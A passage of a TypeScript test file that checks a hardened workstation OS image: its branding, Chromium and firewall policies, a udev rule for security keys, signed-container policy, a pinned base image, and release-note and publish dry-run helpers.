    for (const f of files.filter((x) => x.endsWith(".mjs"))) { const t = readFileSync(f, "utf8"); expect(t, f).not.toMatch(/sampleBackend|sample-kb|Demo Supplier GmbH/); }
    expect(readFileSync(join(out, "workstation.nft"), "utf8")).toMatch(/@N1_HOST@.*@N1_PORT@|@N1_PORT@/s);
    rmSync(out, { recursive: true, force: true });
  }, 120_000);
  it("os-release says Purser OS Workstation; the browser, firewall, USB and key rules are what the docs say", () => {
    const f = readFileSync(join(WS, "rootfs/usr/libexec/purser/purser-brand-os-release"), "utf8");
    expect(f).toMatch(/NAME="Purser OS Workstation"/);
    const br = JSON.parse(readFileSync(join(WS, "rootfs/etc/chromium/policies/managed/purser.json"), "utf8")) as Record<string, unknown>;
    expect(br).toMatchObject({ MetricsReportingEnabled: false, HttpsOnlyMode: "force_enabled", PostQuantumKeyAgreementEnabled: true, NativeMessagingAllowlist: ["com.purser.pq_key_host"] });
    const cr = JSON.parse(readFileSync(join(WS, "rootfs/usr/lib/purser/cloud-browser/zz-purser-cloud-profile.json"), "utf8")) as Record<string, unknown>;
    expect(cr).toMatchObject({ ProxySettings: { ProxyServer: "127.0.0.1:8452" }, DeveloperToolsAvailability: 2 });
    expect(readFileSync(join(WS, "rootfs/etc/firewalld/zones/purser.xml"), "utf8")).toMatch(/target="DROP"/);
    expect(readFileSync(join(WS, "rootfs/usr/lib/udev/rules.d/72-purser-security-keys.rules"), "utf8")).toMatch(/GROUP="purser-vaultui", MODE="0660", TAG-="uaccess"/);
    const pol = JSON.parse(readFileSync(join(WS, "rootfs/etc/containers/policy.json"), "utf8")) as { transports: { docker: Record<string, { type: string }[]> } };
    expect(pol.transports.docker["ghcr.io/agamemnon-coder/purser-os-workstation"]![0]!.type).toBe("sigstoreSigned");
    expect(readFileSync(join(WS, "Containerfile"), "utf8")).toMatch(/FROM \$\{BASE\}[\s\S]*bootc container lint/);
    expect(readFileSync(join(WS, "Containerfile"), "utf8")).toMatch(/fedora-silverblue:45@sha256:[0-9a-f]{64}/);
  });
  it("the release notes come from merged pull requests, and the dry run says what would stop publish.yml", () => {
    const d = draftNotes("2026-12-02\tMerge pull request #542 from agamemnon-coder/x\tPurser v1.7.0: bank file\n2026-12-01\tFix CI flake (#540)\t\n", "v1.6.1", "agamemnon-coder/x402-business-agents");
    expect(d.count).toBe(2);
    expect(d.markdown).toContain("[#542]");
    const r = dryRun("v1.8.0", { releases: [], tags: [{ name: "v1.8.0", sha: "a".repeat(40) }], ci: [{ workflow: "CI", state: "failure", sha: "aaaaaaa", at: "", url: "" }] }, { sdk: "1.8.0", mcp: "1.8.0" });
    expect(r.ok).toBe(false);
    expect(r.checks.find((c) => c.name === "CI on main is green")!.ok).toBe(false);
  });
});
